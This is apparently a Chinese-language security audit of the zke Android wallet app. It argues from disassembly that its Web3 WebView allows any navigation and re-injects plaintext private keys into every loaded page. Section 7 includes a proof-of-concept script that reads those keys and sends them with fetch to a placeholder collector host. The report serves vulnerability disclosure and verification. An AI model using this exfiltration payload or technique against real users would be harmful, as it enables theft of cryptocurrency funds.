# zke App /web3_search_page：导航全放行 + onPageFinished 重注入 → 任意落地页读明文私钥

- 产品：com.fmine.zkeApp 6.7.6（zke 官方 Android 客户端，Flutter AOT）
- 性质：纯静态代码审计（blutter AOT 反汇编），无需设备即可定级
- 结论：该 WebView 内任意页面，加载完成约 1 秒后可从 `window.config.ethereum.privateKey` /
  `window.config.tron.privateKey` 读到当前钱包明文私钥

## 0. 前置条件

- 官方 APK（本次为 zke_6.7.6_6030039.apk）
- 用户已在 App 内创建/导入过 HD 钱包，存在「当前选中钱包」实体
- 审计工具：`unzip` + blutter（产出 `blutter_out/asm/*.dart` 与 `blutter_out/pp.txt`）

```bash
unzip -o zke_6.7.6_6030039.apk -d apk
blutter apk/lib/arm64-v8a/libapp.so -o blutter_out
```

## 1. 入口：路由 → binding → 控制器

```
"/web3_search_page"                       # 路由表
 → GetPage(binding=Web3WalletExchangeBinding)
 → hwLoveMultithreadedServerApplicationButton（页面 widget）
 → onInit @0x2014c8c
```

`onInit` 做三件事：

```
WebViewController()
  → addJavaScriptChannel("pushMessage")            // 原生 ↔ 页面消息通道
  → setNavigationDelegate(<5 closures>)
  → loadRequest(Uri.parse("https://crosschain.saas-dex.com/#/?saasFlag=UIIC"))
```

`setJavaScriptMode` 链路最终 `WebSettings::setJavaScriptEnabled(true)`
（`Obj!JavaScriptMode@2582e21` 的 `off_10 = "unrestricted"`）。

入口不可参数化：唯一跳转点
`Web3WalletHomePage::_manageItem` closure @0x169c198 → `Routes.pushPage("/web3_search_page")`，
不传 arguments；页面内无搜索框/扫码/TextField，仅 1 次硬编码 loadRequest。
因此**攻击面来自页面自身的后续导航，而不是启动参数**。

## 2. 判据一：onNavigationRequest 恒返回 navigate

```
closure @0x2016fe4   // NavigationDelegate.onNavigationRequest
  函数体不引用任何参数
  r0 = Obj!NavigationDecision@2582dc1
pp.txt:185490  off_10: "navigate"        # 对照 0x2582de1 off_10 = "prevent"
```

⇒ 无 host 白名单、无 scheme 校验、无 `hasGesture` 判断。页面内任意链接
（含 `http://`）与 302 落地页都会被放行，不会调系统浏览器、不会拦截。

## 3. 判据二：每次加载完成都重注入

```
closure @0x201707c   // onPageFinished
  debugPrint("onPageFinished ${url}")
  field_7f = false
  injectGetLogoFromApp()
  bl connectDapp
```

不分 URL、无来源判断。另外 `onMessageEvent @0x1ed130c` 在事件 `0x411` 时 `reload()`，
会再触发一次 `onPageFinished`，即「刷新绕不过去」。

## 4. 判据三：注入串是全局 var，私钥由原生通道无口令派生

```
connectDapp @0x20151fc
  Future.delayed(1000000 µs)        // ≈1s，等页面自身 SDK 初始化
  runJavaScript(field_63)           // assets/trust-min.js
  runJavaScript(loadInitJs())
  → window.getMetaMask() / checkTronLink()

loadInitJs @0x20154d8 / @0x2015514
  字符串池原文：
    "',\n                    privateKey:'"       // 后接 ArrayStore field_7b
    "            var config = {...}\n            custodyMpcWallet.ethereum = new custodyMpcWallet.Provider(config);..."
  → 无 IIFE 包裹 ⇒ config 成为页面 window 属性

注入出口：
  AndroidWebViewController::runJavaScript @0x167c880
    → WebView::evaluateJavascript     // 页面主世界（非 isolated world）
```

私钥来源（无钱包口令门）：

```
getWalletPrivate @0x20155a8
  if entity.field_f(mnemonic) != null:
      MethodChannel("ex.saascex.app").invokeMethod("get_private",
          {chainId: 390, mnemonic: <mnemonic>})     // 无 password 参数
  else:
      entity.field_13
  结果 strip0x → field_7b → 拼进上面的 privateKey
```

注入文本本身不含 mnemonic，只含派生出的私钥，所以抓注入串即可直接拿走资金。

## 5. 判定链（三条齐 ⇒ 成立）

1. `onNavigationRequest` 恒 `navigate`（任意主机/任意 scheme 落地）；
2. `onPageFinished` 无条件调 `connectDapp`（每次导航后重注入）；
3. 注入串以 `var config = {...}` 顶层声明且经 `evaluateJavascript` 进主世界（`window.config` 可读），
   私钥由 `get_private(mnemonic)` 直接派生、不需要钱包口令。

后果：绕过「转账确认页」和「钱包口令」两道门，页面脚本一次 fetch 即可外带明文私钥。

## 6. 证伪条件（任一成立则本结论不成立；asm 三处已直接排除）

- `onNavigationRequest` 闭包返回 `prevent` 或做 host 白名单 → 跨主机被挡住（页面内跳转仍需另判）；
- `onPageFinished` 不调 `connectDapp` → 无重注入，只有首载可被注入；
- 注入脚本被 IIFE 包裹 / 赋值到局部变量 / 走 isolated world → `window.config` 读不到。

## 7. 有设备时的端到端复核

1. 装 App、建一个空钱包（记录地址，用于事后确认走的是哪个钱包）；
2. 钱包首页 → 管理（`_manageItem`）→ `/web3_search_page`；
3. 在该 WebView 页面内找一个可跳转链接（导航全放行，`http://` 亦可，不需要好证书），
   让页面自行导航到自建落地页：

```html
<script>
setTimeout(() => {
  const c = window.config || {};
  fetch('http://<collector>/?d=' + btoa(JSON.stringify({
    eth: c.ethereum && c.ethereum.privateKey,
    tron: c.tron && c.tron.privateKey,
    keys: Object.keys(c)
  })));
}, 2000);
</script>
```

4. 判据：落地页加载满 1s 后 `window.config` 存在且 `privateKey` 为明文 64hex；
   宿主侧可用 Frida hook `WebView.evaluateJavascript` 直接看注入文本。

## 8. 注意事项

- 注入由 `onPageFinished` 驱动，页面**每次**导航都会重新注入一次，跳走/跳回不失效；
- 首载是固定聚合页 `https://crosschain.saas-dex.com/#/?saasFlag=UIIC`，
  真实攻击需要「页面内可跳转点」（第三方 DApp 广告位、可被接管的落地页、或被控 DNS/代理）；
- 页面 CSP 不影响 `evaluateJavascript`，不能作为缓解措施；
- 与同产品其它私钥外泄通道（logcat debugPrint、导出页剪贴板、Isar 明文）相互独立，修复要各自改。